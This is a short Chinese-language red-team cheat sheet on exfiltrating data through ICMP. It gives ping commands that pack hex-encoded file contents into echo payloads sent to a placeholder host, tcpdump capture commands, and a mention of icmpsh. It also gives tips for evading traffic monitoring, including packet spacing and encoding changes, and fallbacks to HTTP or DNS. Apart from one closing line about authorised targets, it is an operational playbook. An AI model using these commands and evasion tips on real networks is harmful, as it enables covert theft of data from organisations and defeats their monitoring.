# ICMP 外带

## 入口

ICMP 常被放行。用 ping 载荷带数据。

```bash
ping -c 1 -p 41424344 TARGET
```

## 命令

| 目标 | 命令 |
|---|---|
| 发载荷 | `ping -c 1 -p $(xxd -p f \| head -c 32) TARGET` |
| 抓包 | `tcpdump -i any icmp -n -X` |
| 分块 | 每包 ≤ 32 字节 |
| 编码 | hex 或 base64 分段 |

```bash
ping -c 1 -p 64617461 TARGET
tcpdump -i any -nn icmp and host TARGET
```

带数据用自写 raw socket 或 `icmpsh`，单包载荷从 32 字节起试。

冷启动先 `ping -c 3` 确认双向可达，再上载荷。

## 判据

| 判据 | 通过标准 |
|---|---|
| 包到达 | 监听端看到 ICMP |
| 载荷正确 | hex 解码后一致 |

`tcpdump` 看到 echo 包长度与明文对应即通；丢包率低于 5% 才算可用。

包间隔大于 500 ms，才不被流量设备判为扫描。

单向可达（只出不进）也能外带，先测回包再定方案。

## 产出

发送命令 + 抓包片段 + 解码结果。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 无包 | ICMP 被禁 | 换 HTTP |
| 载荷被改 | 中间设备 | 换编码 |

ICMP 被策略全禁，先试 type 8 与 type 0；大包分片被丢，单包控制在 1400 字节内；限速让吞吐低于 1 KB/s，改走 DNS。

MTU 小于 576 时单包载荷要减半，否则分片被丢。

## 边界

只在授权目标上测试。
